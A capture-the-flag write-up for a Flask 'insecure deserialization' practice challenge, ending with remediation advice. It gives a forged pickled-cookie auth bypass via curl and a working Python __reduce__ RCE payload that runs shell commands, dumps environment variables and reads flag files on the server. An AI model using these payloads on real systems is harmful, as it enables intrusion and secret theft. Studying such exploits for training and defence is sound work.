# CTFRoom — "enhanced_flask" (Web / Insecure Deserialization)

Worked example for `references/pickle-deserialization.md`. Practice challenge; flag redacted
(no flag sharing). Two solutions: a minimal auth bypass and the general RCE.

## Challenge
A Flask app that lets you add items to a list and renders them. A zip provides the source
(`app.py`, `Dockerfile`, `requirements.txt`, `pickle.jpg`). Goal: retrieve the hidden flag.

## Recon
- Stack: Flask 2.1.2 / Werkzeug 2.0.3 / Python 3.8 (confirmed by the live `Server:` header).
  App runs on Flask's default port **5000** (the `app.run()` with no port — a recon gotcha:
  port 80 was closed; the instance was on `:5000`).
- Flag is injected via the `FLAG` env var; `/admin` prints it.
- `pickle.jpg` filename + `import pickle` in source → deserialization, not the SSTI the prompt
  hints at. **Reading the source flipped the hypothesis** — do it before attacking.

## Vulnerability
`pickle.loads(base64.b64decode(cookie))` runs on attacker-controlled cookies:
- `contents` on `/` and `/add` (items list)
- `user` on `/admin`: `if pickle.loads(...) == 'admin': return flag`  ← trusts the cookie as identity

## Solution A — auth bypass (cheapest, intended)
`/admin` only checks that the unpickled `user` cookie equals the string `'admin'`. Forge it:

```bash
C=$(python3 -c "import pickle,base64;print(base64.b64encode(pickle.dumps('admin')).decode())")
curl -s http://TARGET:5000/admin -b "user=$C"     # -> Welcome, admin! Here is the flag: flag{REDACTED}
```

## Solution B — RCE via `__reduce__` (general technique)
Works when no convenient `== 'admin'` check exists. Make `loads()` return a **list** (so the
app's `isinstance(items, list)` check passes and each line renders back = exfil channel):

```python
import pickle, base64, urllib.request, re
CMD_EXPR = "__import__('os').popen('id; env; cat /flag* 2>/dev/null').read().splitlines()"
class RCE:
    def __reduce__(self):
        return (eval, (CMD_EXPR,))          # eval runs on the SERVER during loads()
payload = base64.b64encode(pickle.dumps(RCE())).decode()
req = urllib.request.Request("http://TARGET:5000/", headers={"Cookie": f"contents={payload}"})
html = urllib.request.urlopen(req, timeout=20).read().decode()
print(re.findall(r"flag\{[^}]*\}", html))
```
Building the payload with `dumps()` is safe locally; only the server's `loads()` executes it.

## Flag
`flag{REDACTED}` — retrieved and submitted by hand on CTFRoom.

## Lessons / fix
- `pickle.loads()` on any client-controlled input is RCE by design.
- Fix: data-only format (JSON) + HMAC / `itsdangerous`; keep session state server-side.
- Take the cheapest sufficient attack (A) first; learn the general one (B) for harder targets.
